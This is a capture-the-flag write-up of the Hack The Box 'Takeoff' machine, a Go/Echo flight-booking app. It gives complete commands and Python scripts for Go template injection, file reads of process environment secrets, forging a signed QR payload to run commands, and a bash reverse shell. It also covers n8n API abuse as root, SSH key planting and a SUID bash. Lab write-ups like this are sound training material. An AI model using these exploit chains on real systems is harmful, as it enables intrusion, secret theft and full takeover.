# HTB Writeup — Takeoff (HTB Airways Booking)

- **IP:** `10.129.89.25`
- **Hostname:** `takeoff.htb`
- **OS:** Linux (Debian 13)
- **Difficulty:** Hard
- **Status:** ✅ PWNED — user and root flags captured

---

## Table of Contents

1. [Enumeration](#1-enumeration)
2. [Web Application Recon](#2-web-application-recon)
3. [Account Registration & Booking Flow](#3-account-registration--booking-flow)
4. [Server-Side Template Injection (Ticket Notes)](#4-server-side-template-injection-ticket-notes)
5. [Method Confusion → Arbitrary File Read](#5-method-confusion--arbitrary-file-read)
6. [Post-Exploitation Enumeration](#6-post-exploitation-enumeration)
7. [The QR Code — Gob + HMAC Reverse Engineering](#7-the-qr-code--gob--hmac-reverse-engineering)
8. [Forging a Signed QR Payload → RCE](#8-forging-a-signed-qr-payload--rce)
9. [n8n Pivot — Root in Container](#9-n8n-pivot--root-in-container)
10. [Bind-Mount Pivot → user.txt](#10-bind-mount-pivot--usertxt)
11. [SSH as kpark](#11-ssh-as-kpark)
12. [SUID Bash → root.txt](#12-suid-bash--roottxt)
13. [Flags](#13-flags)
14. [Attack Chain Summary](#14-attack-chain-summary)
15. [Key Lessons](#15-key-lessons)

---

## 1. Enumeration

### Nmap Scan

```bash
nmap -sC -sV -p- -oA takeoff 10.129.89.25
```

**Results:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    nginx
|_http-title: Book a Seat, See the World - HTB Airways Booking
```

### Virtual Host

```bash
echo "10.129.89.25 takeoff.htb" | sudo tee -a /etc/hosts
```

---

## 2. Web Application Recon

```bash
whatweb http://takeoff.htb
gobuster dir -u http://takeoff.htb -w /usr/share/wordlists/dirb/common.txt -x php,txt
```

**Findings:**

- `X-Powered-By: Echo` — Go web framework (Echo)
- Routes requiring auth: `/dashboard`, `/boards`, `/profile`, `/notifications`, `/search` (all redirect to `/sign-in`)
- `/sign-up` publicly accessible

App is a flight-booking SPA-style site built with htmx + server-rendered Go templates.

---

## 3. Account Registration & Booking Flow

### Sign up / sign in (form-encoded, not JSON)

```bash
curl -s -i -c cookies.txt -X POST http://takeoff.htb/sign-up \
  --data-urlencode "name=test" \
  --data-urlencode "email=test2@test.com" \
  --data-urlencode "password=12341234" \
  --data-urlencode "terms=on"

curl -s -i -c cookies.txt -b cookies.txt -X POST http://takeoff.htb/sign-in \
  --data-urlencode "email=test2@test.com" \
  --data-urlencode "password=12341234"
```

Response sets `session_token` — a JWT (HS256) with claims `user_id`, `exp`, `iat`, `iss: takeoff.htb`.

### Completing a booking to obtain a PNR

```bash
# search
curl -s -b cookies.txt "http://takeoff.htb/search/results?origin=CRN&destination=GLW&date=2026-12-03"
# → pick a /schedules/<id> (e.g. 6705)

# start booking
curl -s -i -c cookies.txt -b cookies.txt -X POST http://takeoff.htb/book/start \
  --data-urlencode "schedule_id=6705" \
  --data-urlencode "seat_ids=121"
# → Location: /book/<PNR>/passengers   (e.g. E89R32)

# passenger
curl -s -i -c cookies.txt -b cookies.txt -X POST http://takeoff.htb/book/E89R32/passengers \
  --data-urlencode "full_name=John Doe" \
  --data-urlencode "dob=1990-01-01" \
  --data-urlencode "id_type=passport" \
  --data-urlencode "id_number=X123456"

# payment card
curl -s -i -c cookies.txt -b cookies.txt -X POST http://takeoff.htb/payment-cards \
  --data-urlencode "pan=4242424242424242" \
  --data-urlencode "cardholder_name=test" \
  --data-urlencode "exp_month=12" \
  --data-urlencode "exp_year=2030"

# pay
curl -s -i -c cookies.txt -b cookies.txt -X POST http://takeoff.htb/book/E89R32/payment \
  --data-urlencode "payment_card_id=1"
# → Location: /book/E89R32/confirmation
```

A confirmed booking is required to reach the **Trip Management** page (`/trips/E89R32`), which exposes the vulnerable feature.

---

## 4. Server-Side Template Injection (Ticket Notes)

The trip management page includes a "Notes" feature:

```
POST /tickets/E89R32/notes
Content-Type: application/x-www-form-urlencoded

notes=<user input>
```

The notes field is rendered on `/tickets/E89R32/preview` (and in the downloadable PDF ticket) through a Go `text/template` engine — **not** escaped like `html/template`.

### Confirming SSTI

```bash
curl -s -i -c cookies.txt -b cookies.txt -X POST http://takeoff.htb/tickets/E89R32/notes \
  --data-urlencode 'notes={{print "NOTEHIT"}}{{printf "R%dR" 1337}}'

curl -s -b cookies.txt "http://takeoff.htb/tickets/E89R32/preview"
```

Rendered output: `NOTEHITR1337R` — confirms the payload executes as a Go template, not a static string. (Go templates don't support arithmetic operators like `{{7*7}}` the way Jinja2/Twig do — only function/pipeline calls render.)

### Dumping the template context

```bash
curl -s -i -c cookies.txt -b cookies.txt -X POST http://takeoff.htb/tickets/E89R32/notes \
  --data-urlencode 'notes={{printf "%T" .}}'
```

Result:

```go
*handlers.notesCtx
```

Two exported fields exist (`Request`, `User`), but the root context object itself satisfies Echo's `echo.Context` interface, which exposes a `.File(path string) error` method.

---

## 5. Method Confusion → Arbitrary File Read

Per [OnSecurity's Go SSTI method-confusion research](https://onsecurity.io/article/go-ssti-method-research/), Go templates can invoke **promoted methods** on an embedded/anonymous field. The handler's context struct (`handlers.notesCtx`) is passed directly as `.` to the template, and critically, the underlying object satisfies `echo.Context` which has a `.File(path string) error` method. Calling `{{.File "path"}}` directly on the root context reaches this method.

### Arbitrary file read confirmed

```bash
curl -s -i -c cookies.txt -b cookies.txt -X POST http://takeoff.htb/tickets/E89R32/notes \
  --data-urlencode 'notes={{.File "/etc/passwd"}}'

curl -s -b cookies.txt "http://takeoff.htb/tickets/E89R32/preview"
```

**Result — full arbitrary file read as `www-data`:**

```
root:x:0:0:root:/root:/bin/bash
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
kpark:x:1001:1001:Keith Park,,,:/home/kpark:/bin/bash
vmiller:x:1000:1000::/home/vmiller:/bin/bash
```

Two interactive local users identified: **`kpark`** and **`vmiller`**.

### Helper script

```python
#!/usr/bin/env python3
import sys, re, requests

BASE = "http://takeoff.htb"
PNR  = "E89R32"

def read_file(path, cookies):
    payload = '{{.File "%s"}}' % path
    requests.post(f"{BASE}/tickets/{PNR}/notes", data={"notes": payload}, cookies=cookies)
    r = requests.get(f"{BASE}/tickets/{PNR}/preview", cookies=cookies)
    m = re.search(r'ticket-preview-notes-body">(.*?)</div></div><div class="ticket-preview-bottom"', r.text, re.S)
    return m.group(1) if m else "[no match]\n" + r.text[:500]

if __name__ == "__main__":
    cookies = {"session_token": sys.argv[1]}
    print(read_file(sys.argv[2], cookies))
```

A second helper sends a raw template expression (no `.File` wrapping) so probes are tested directly:

```python
#!/usr/bin/env python3
import sys, re, requests

BASE = "http://takeoff.htb"
PNR  = "E89R32"

def send(tpl, cookies):
    requests.post(f"{BASE}/tickets/{PNR}/notes", data={"notes": tpl}, cookies=cookies)
    r = requests.get(f"{BASE}/tickets/{PNR}/preview", cookies=cookies)
    m = re.search(r'ticket-preview-notes-body">(.*?)</div></div><div class="ticket-preview-bottom"', r.text, re.S)
    return m.group(1) if m else r.text[:400]

if __name__ == "__main__":
    print(send(sys.argv[1], sys.argv[2]))
```

---

## 6. Post-Exploitation Enumeration

### Process environment (`/proc/self/environ`)

```
TICKET_VALIDATION_TOKEN=JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR
N8N_API_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIwNzU4NzZmZS05ZDVjLTRlYzMtOWZmZS1lMTE1OWJiNzkwZWEiLCJpc3MiOiJuOG4iLCJhdWQiOiJwdWJsaWMtYXBpIiwianRpIjoiYTRhZjI4MDQtNjlhYS00NzRkLWEyMTYtMDk5ZTRmZWJkZGJmIiwiaWF0IjoxNzg4MTk1NzEzfQ.RwDUTt7IRDTD9xjc944ioBnth2fupQtsimazdzLzAOo
```

### Process memory map (`/proc/self/maps`)

Revealed the running binary's absolute path:

```
/opt/htb-airways/booking/htb-air
```

### systemd unit (`/lib/systemd/system/htb-air.service`)

```ini
[Unit]
Description=HTB Airways booking server
After=network-online.target docker.service nginx.service
Wants=network-online.target
Requires=docker.service

[Service]
Type=simple
User=www-data
Group=www-data
WorkingDirectory=/opt/htb-airways/booking
ExecStart=/opt/htb-airways/booking/htb-air
Restart=on-failure
RestartSec=5

Environment=TICKET_VALIDATION_TOKEN=...
Environment=N8N_API_KEY='...'

PrivateTmp=true
ProtectHome=true
ProtectSystem=strict
ProtectKernelTunables=true
ProtectKernelModules=true
ProtectControlGroups=true
RestrictSUIDSGID=true
RestrictRealtime=true
LockPersonality=true
```

Key takeaways:
- `Requires=docker.service` — the app depends on a running Docker daemon.
- `ProtectHome=true` blocks LFI access to `/home/*` and `/root` (confirmed: these paths return permission denied via the file-read gadget).
- `ProtectSystem=strict` makes most of the root filesystem read-only.

### Listening ports (`/proc/net/tcp`, hex-decoded)

| Hex port | Decimal | Likely service |
|---|---|---|
| `0CEA` | 3306 | MySQL/MariaDB (containerized) |
| `162E` | 5678 | n8n (matches `N8N_API_KEY`) |
| `0BB8` | 3000 | Internal app port (behind nginx) |
| `0050` | 80 | nginx (external) |
| `0016` | 22 | sshd (external) |

### Mount info (`/proc/self/mountinfo`)

Revealed the container topology:
- `/home` and `/root` are replaced with `/systemd/inaccessible/dir` (systemd hardening).
- `/tmp` is a per-service tmpfs.
- Two Docker overlay mounts at `/var/lib/docker/rootfs/overlayfs/f1bfbbddcdd4…` and `.../13fafb60ca92…` — permission-denied from `www-data`.

### First dead ends

- `/opt/htb-airways/booking/*.go` — source not deployed (binary only).
- `/home/kpark/...`, `/root/.n8n/...` — `ProtectHome=true` blocks.
- `/var/lib/docker/*` — mode `0700 root:root`, `www-data` can't read.

---

## 7. The QR Code — Gob + HMAC Reverse Engineering

The ticket preview page embeds a QR code as a base64 PNG data URI. Extract it:

```bash
curl -s -b "session_token=$COOKIE" "http://takeoff.htb/tickets/E89R32/preview" > preview.html
grep -a -oP 'src="data:image/png;base64,\K[^"]+' preview.html | head -1 > qr.b64
tr -d '\n\r' < qr.b64 > qr_clean.b64
base64 -d qr_clean.b64 > qr.png
file qr.png     # PNG image data, 168 x 168, 1-bit colormap
```

Decode the QR:

```bash
sudo apt install -y zbar-tools
zbarimg -q --raw qr.png > qr_raw.bin
wc -c qr_raw.bin    # 377 bytes
xxd qr_raw.bin | head
```

The QR content is base64 text (not raw Gob). Decode it:

```python
python3 - <<'PY'
import base64
raw = base64.b64decode(open("qr_raw.bin","rb").read().strip())
gob, sig = raw[:-32], raw[-32:]
print("gob len:", len(gob), "sig:", sig.hex())
print("gob head:", gob[:40])
print("gob tail:", gob[-160:])
PY
```

Output:

```
gob len: 250  sig: 546858764e4b706b4e2b7461372f7a3642447357617655614634594b6e6f530a
gob head: b'N\x10\x00\x1d*gob.VerifyTicketAuthenticity\x7f\x03\x01\x01\x18Ve'
gob tail: b'...NotifyCmd":"check-in-notify --pnr E89R32 --email test2@test.com"}\x00'
```

The Gob payload decodes to:

```go
gob.VerifyTicketAuthenticity{Data: []byte(`{"PNR":"E89R32","Token":"7279008aa832ccca4b621bc0eb757b36","Seat":"11A","Passenger":"John Doe","NotifyCmd":"check-in-notify --pnr E89R32 --email test2@test.com"}`)}
```

The JSON carries a `NotifyCmd` field — the command the server runs on check-in.

### Verify the HMAC construction

```python
python3 - <<'PY'
import hmac, hashlib, base64
raw = base64.b64decode(open("qr_raw.bin","rb").read().strip())
gob, sig = raw[:-32], raw[-32:]
key = b"JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR"
m = hmac.new(key, gob, hashlib.sha256).digest()
print("raw gob HMAC:", m == sig)   # → True
PY
```

Construction confirmed: `base64(gob_bytes || HMAC-SHA256(key=TICKET_VALIDATION_TOKEN, data=gob_bytes))`.

---

## 8. Forging a Signed QR Payload → RCE

The endpoint accepts the base64 payload at `/api/check-in` under the field name `qr_data`. Try the original unmodified QR first to confirm parsing:

```bash
COOKIE='...'
ORIG=$(cat qr_raw.bin | tr -d '\n\r')
curl -s -i -b "session_token=$COOKIE" -H 'Content-Type: application/json' \
  -X POST http://takeoff.htb/api/check-in -d "{\"qr_data\":\"$ORIG\"}"
```

Response: `200` with the decoded payload — confirms the endpoint and field name.

### Forge the payload — byte-length-preserving approach

The cleanest way to rebuild the Gob without fighting the encoding/gob type registry is to preserve the exact byte length of the original and only swap the JSON. Since the Gob encoding contains a length-prefixed `Data` field, keeping the JSON length identical means no other framing changes — the resulting stream is a valid Gob with a correctly signed HMAC.

Original `NotifyCmd`: `check-in-notify --pnr E89R32 --email test2@test.com` (51 chars). Pad our new command with a shell comment to match:

```python
#!/usr/bin/env python3
"""forge_gob.py — byte-length-preserving Gob payload forge for Takeoff check-in."""
import base64, hmac, hashlib, json, sys

def main():
    cmd = sys.argv[1]
    key = sys.argv[2].encode()

    raw = base64.b64decode(open("qr_raw.bin","rb").read().strip())
    gob, _ = raw[:-32], raw[-32:]

    idx = gob.find(b'{"PNR"')
    json_end = len(gob) - 1  # trailing 0x00
    orig_json = gob[idx:json_end]
    orig = json.loads(orig_json)
    orig_cmd = orig["NotifyCmd"]
    pad_needed = len(orig_cmd) - len(cmd)
    if pad_needed < 0:
        sys.exit(f"cmd too long: {len(cmd)} > {len(orig_cmd)}")
    if pad_needed == 0:
        new_cmd = cmd
    elif pad_needed == 1:
        new_cmd = cmd + ' '
    elif pad_needed == 2:
        new_cmd = cmd + '  '
    else:
        new_cmd = cmd + ' # ' + 'x' * (pad_needed - 3)
    assert len(new_cmd) == len(orig_cmd)

    orig["NotifyCmd"] = new_cmd
    new_json = json.dumps(orig, separators=(',',':')).encode()
    assert len(new_json) == len(orig_json)

    new_gob = gob[:idx] + new_json + gob[json_end:]
    assert len(new_gob) == len(gob)

    new_sig = hmac.new(key, new_gob, hashlib.sha256).digest()
    print(base64.b64encode(new_gob + new_sig).decode())

if __name__ == "__main__":
    main()
```

### Confirm byte-for-byte header match

```bash
python3 -c "import base64; print('orig  :', base64.b64decode(open('qr_raw.bin','rb').read())[:15].hex())"
```

Any forged payload must start with the same 15 bytes — the Gob first-message header and the `*gob.VerifyTicketAuthenticity` type name.

### First RCE — confirm code execution

```bash
python3 forge_gob.py "id > /tmp/whoami # xxxxxxxxxxxxxxxxxxxxxxxxxxxxx" "$TICKET_VALIDATION_TOKEN" > payload.b64
PAYLOAD=$(cat payload.b64)

curl -s -o /dev/null -w "%{http_code}\n" -b "session_token=$COOKIE" \
  -H 'Content-Type: application/json' \
  -X POST http://takeoff.htb/api/check-in -d "{\"qr_data\":\"$PAYLOAD\"}"

python3 lfi.py "$COOKIE" /tmp/whoami
```

Output:

```
200
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**RCE as `www-data` confirmed.**

### Get a reverse shell

```bash
# Kali
nc -lvnp 4444
```

```bash
python3 forge_gob.py "bash -i >&/dev/tcp/10.10.15.42/4444 0>&1" "$TICKET_VALIDATION_TOKEN" > shell.b64
PAYLOAD=$(cat shell.b64)
curl -s -b "session_token=$COOKIE" -H 'Content-Type: application/json' \
  -X POST http://takeoff.htb/api/check-in -d "{\"qr_data\":\"$PAYLOAD\"}"
```

Listener catches `www-data@takeoff:/opt/htb-airways/booking$`. Upgrade the PTY:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## 9. n8n Pivot — Root in Container

The `N8N_API_KEY` from `/proc/self/environ` authenticates against the n8n Public API at `127.0.0.1:5678` — reachable from inside the shell.

### Confirm access

```bash
KEY='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIwNzU4NzZmZS05ZDVjLTRlYzMtOWZmZS1lMTE1OWJiNzkwZWEiLCJpc3MiOiJuOG4iLCJhdWQiOiJwdWJsaWMtYXBpIiwianRpIjoiYTRhZjI4MDQtNjlhYS00NzRkLWEyMTYtMDk5ZTRmZWJkZGJmIiwiaWF0IjoxNzg4MTk1NzEzfQ.RwDUTt7IRDTD9xjc944ioBnth2fupQtsimazdzLzAOo'
curl -s http://127.0.0.1:5678/api/v1/workflows -H "X-N8N-API-KEY: $KEY" | head -c 300
```

Returns the workflow list. Now create a workflow with a Webhook trigger and an Execute Command node:

```bash
cat > /tmp/wf.json <<'EOF'
{
  "name": "pwn",
  "nodes": [
    {"parameters": {}, "id": "trigger", "name": "Webhook", "type": "n8n-nodes-base.webhook",
     "typeVersion": 1, "position": [250,300], "webhookId": "pwnhook"},
    {"parameters": {"command": "id > /root/user.txt.read"},
     "id": "exec", "name": "Execute Command", "type": "n8n-nodes-base.executeCommand",
     "typeVersion": 1, "position": [450,300]}
  ],
  "connections": {"Webhook": {"main": [[{"node": "Execute Command", "type": "main", "index": 0}]]}},
  "settings": {}
}
EOF

WF=$(curl -s -X POST http://127.0.0.1:5678/api/v1/workflows \
  -H "X-N8N-API-KEY: $KEY" -H "Content-Type: application/json" -d @/tmp/wf.json)
WF_ID=$(echo "$WF" | python3 -c 'import sys,json;print(json.load(sys.stdin)["id"])')
curl -s -X POST "http://127.0.0.1:5678/api/v1/workflows/$WF_ID/activate" \
  -H "X-N8N-API-KEY: $KEY" >/dev/null
curl -s "http://127.0.0.1:5678/webhook/pwnhook"    # → {"message":"Workflow was started"}
```

The Execute Command node runs as `uid=0(root)` inside the n8n container. Fetch the execution output:

```bash
curl -s "http://127.0.0.1:5678/api/v1/executions?workflowId=$WF_ID&limit=1&includeData=true" \
  -H "X-N8N-API-KEY: $KEY" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d["data"][0]["data"]["resultData"]["runData"]["Execute Command"][0]["data"]["main"][0][0]["json"]["stdout"])'
```

**Root in the container confirmed.**

---

## 10. Bind-Mount Pivot → user.txt

Container mount info:

```
/dev/sda4 /root ext4 rw,relatime,errors=remount-ro 0 0
```

The n8n container's `/root` is a bind mount of the host's `/home/kpark` (confirmed by matching the `user.txt` file, owned by `root:1001` with mode `640`, and a diagnostic dump showing kpark's home files).

### Read the user flag directly

Modify the workflow command to `cat /root/user.txt` and trigger it:

```bash
cat > /tmp/wfflag.json <<'EOF'
{
  "name": "flag",
  "nodes": [
    {"parameters": {}, "id": "t", "name": "Webhook", "type": "n8n-nodes-base.webhook",
     "typeVersion": 1, "position": [250,300], "webhookId": "flaghook"},
    {"parameters": {"command": "echo USER:; cat /root/user.txt; echo; echo WHO:; id"},
     "id": "e", "name": "Execute Command", "type": "n8n-nodes-base.executeCommand",
     "typeVersion": 1, "position": [450,300]}
  ],
  "connections": {"Webhook": {"main": [[{"node": "Execute Command", "type": "main", "index": 0}]]}},
  "settings": {}
}
EOF

WF=$(curl -s -X POST http://127.0.0.1:5678/api/v1/workflows \
  -H "X-N8N-API-KEY: $KEY" -H "Content-Type: application/json" -d @/tmp/wfflag.json)
WF_ID=$(echo "$WF" | python3 -c 'import sys,json;print(json.load(sys.stdin)["id"])')
curl -s -X POST "http://127.0.0.1:5678/api/v1/workflows/$WF_ID/activate" -H "X-N8N-API-KEY: $KEY" >/dev/null
curl -s "http://127.0.0.1:5678/webhook/flaghook" >/dev/null
sleep 2

curl -s "http://127.0.0.1:5678/api/v1/executions?workflowId=$WF_ID&limit=1&includeData=true" \
  -H "X-N8N-API-KEY: $KEY" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d["data"][0]["data"]["resultData"]["runData"]["Execute Command"][0]["data"]["main"][0][0]["json"]["stdout"])'
```

Output:

```
USER:
5414e26755a9088833ad5ed6b01d03e9
WHO:
uid=0(root) gid=0(root) groups=0(root)
```

**User flag captured:** `5414e26755a9088833ad5ed6b01d03e9`

---

## 11. SSH as kpark

### Generate key and drop it via the workflow

```bash
# on target shell
ssh-keygen -t ed25519 -f /tmp/k -N ''
cat /tmp/k.pub
# ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIPu13YHrHGF18ptmnT6ttBGH7p6IGWM8QLjvYfQOZZY www-data@takeoff.htb
```

Create a workflow that writes `authorized_keys` and chowns to UID 1001 (kpark's UID on the host — the critical detail; `1000:1000` will fail):

```bash
PUBKEY='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIPu13YHrHGF18ptmnT6ttBGH7p6IGWM8QLjvYfQOZZY www-data@takeoff.htb'

cat > /tmp/wfssh.json <<EOF
{
  "name": "ssh",
  "nodes": [
    {"parameters": {}, "id": "t", "name": "Webhook", "type": "n8n-nodes-base.webhook",
     "typeVersion": 1, "position": [250,300], "webhookId": "sshhook"},
    {"parameters": {"command": "mkdir -p /root/.ssh; echo '$PUBKEY' > /root/.ssh/authorized_keys; chmod 700 /root/.ssh; chmod 600 /root/.ssh/authorized_keys; chown 1001:1001 /root/.ssh /root/.ssh/authorized_keys"},
     "id": "e", "name": "Execute Command", "type": "n8n-nodes-base.executeCommand",
     "typeVersion": 1, "position": [450,300]}
  ],
  "connections": {"Webhook": {"main": [[{"node": "Execute Command", "type": "main", "index": 0}]]}},
  "settings": {}
}
EOF

WF=$(curl -s -X POST http://127.0.0.1:5678/api/v1/workflows \
  -H "X-N8N-API-KEY: $KEY" -H "Content-Type: application/json" -d @/tmp/wfssh.json)
WF_ID=$(echo "$WF" | python3 -c 'import sys,json;print(json.load(sys.stdin)["id"])')
curl -s -X POST "http://127.0.0.1:5678/api/v1/workflows/$WF_ID/activate" -H "X-N8N-API-KEY: $KEY" >/dev/null
curl -s "http://127.0.0.1:5678/webhook/sshhook"; echo
```

### SSH in

```bash
# copy the private key from the target
base64 -w0 /tmp/k
# → paste into Kali, then decode:
echo '<b64>' | base64 -d > /tmp/k
chmod 600 /tmp/k

ssh -i /tmp/k -o StrictHostKeyChecking=no kpark@10.129.89.25
```

Lands as `kpark@takeoff:~$`.

---

## 12. SUID Bash → root.txt

The final step follows from the fact that `/root` (container) = `/home/kpark` (host): a SUID binary placed there works on the host.

### As kpark

```bash
cp /bin/bash /home/kpark/bash
ls -la /home/kpark/bash
# -rwxr-xr-x 1 kpark kpark 1298416 /home/kpark/bash
```

### Trigger the SUID workflow

```bash
cat > /tmp/wfsuid.json <<'EOF'
{
  "name": "suid",
  "nodes": [
    {"parameters": {}, "id": "t", "name": "Webhook", "type": "n8n-nodes-base.webhook",
     "typeVersion": 1, "position": [250,300], "webhookId": "suidhook"},
    {"parameters": {"command": "chown root:root /root/bash; chmod 4755 /root/bash; ls -la /root/bash"},
     "id": "e", "name": "Execute Command", "type": "n8n-nodes-base.executeCommand",
     "typeVersion": 1, "position": [450,300]}
  ],
  "connections": {"Webhook": {"main": [[{"node": "Execute Command", "type": "main", "index": 0}]]}},
  "settings": {}
}
EOF

WF=$(curl -s -X POST http://127.0.0.1:5678/api/v1/workflows \
  -H "X-N8N-API-KEY: $KEY" -H "Content-Type: application/json" -d @/tmp/wfsuid.json)
WF_ID=$(echo "$WF" | python3 -c 'import sys,json;print(json.load(sys.stdin)["id"])')
curl -s -X POST "http://127.0.0.1:5678/api/v1/workflows/$WF_ID/activate" -H "X-N8N-API-KEY: $KEY" >/dev/null
curl -s "http://127.0.0.1:5678/webhook/suidhook"; echo
```

### As kpark — pop the root shell

```bash
ls -la /home/kpark/bash
# -rwsr-xr-x 1 root root 1298416 /home/kpark/bash

/home/kpark/bash -p
# bash-5.2#
id
# uid=1001(kpark) gid=1001(kpark) euid=0(root) groups=1001(kpark)
cat /root/root.txt
```

**Root flag captured:** `4a215f08ef4bf149674d7dbb92aee68a`

> The `-p` flag is essential — without it, bash drops the elevated effective UID.


---

## 13. Attack Chain Summary

```
Nmap (22, 80) → takeoff.htb (Go/Echo flight booking app)
        ↓
Register + book a flight → obtain PNR (E89R32)
        ↓
Ticket "Notes" SSTI: {{print "HIT"}} renders on /tickets/<PNR>/preview
        ↓
Method confusion: {{.File "path"}} reaches echo.Context.File() via promoted method
→ Arbitrary file read as www-data
        ↓
/etc/passwd → users kpark, vmiller identified
/proc/self/environ, /proc/self/maps, systemd unit → TICKET_VALIDATION_TOKEN, N8N_API_KEY, binary path
        ↓
Ticket QR code reverse-engineered: Gob-encoded struct + HMAC-SHA256(TICKET_VALIDATION_TOKEN)
→ NotifyCmd field executed server-side as a shell command on check-in
        ↓
Forge a byte-length-preserving Gob payload with a malicious NotifyCmd, re-sign with leaked HMAC key
→ POST to /api/check-in → RCE as www-data → reverse shell
        ↓
N8N_API_KEY used against local n8n Public API (127.0.0.1:5678)
→ Create Webhook + Execute Command workflow → command runs as root inside n8n container
        ↓
Container's /root is a bind mount of host's /home/kpark
→ cat /root/user.txt via n8n workflow → user flag
        ↓
Drop an SSH public key into /root/.ssh/authorized_keys (chown to UID 1001) via n8n workflow
→ SSH in as kpark
        ↓
Copy /bin/bash to /home/kpark/bash; use n8n workflow (running as container root) to chown root:root + chmod 4755
→ SUID bash owned by root, visible on host as kpark
        ↓
/home/kpark/bash -p → euid=0 → cat /root/root.txt
        ↓
Root flag captured
```

---

## 14. Key Lessons

| Phase | Technique |
|---|---|
| Initial foothold | Go `text/template` SSTI in a user-controlled "ticket notes" field |
| LFI primitive | Method confusion — calling a promoted interface method (`echo.Context.File`) that the dumped struct didn't appear to expose |
| Secret discovery | `/proc/self/environ`, `/proc/self/maps`, and the systemd unit file leaked the HMAC signing key for ticket QR codes |
| RCE | Reverse-engineering a Gob-encoded, HMAC-signed QR payload; forging a new payload with a malicious embedded shell command while preserving byte-length to keep the Gob framing valid |
| Container pivot | A leaked API key (`N8N_API_KEY`) provided authenticated access to a workflow automation tool (n8n) running as root in its own container |
| Container → host | A bind mount between the n8n container's `/root` and the host's `/home/kpark` let container-root actions modify real host files |
| Privilege escalation | Planting a SUID-root copy of `bash` in the bind-mounted directory, executable from the host as `kpark` |

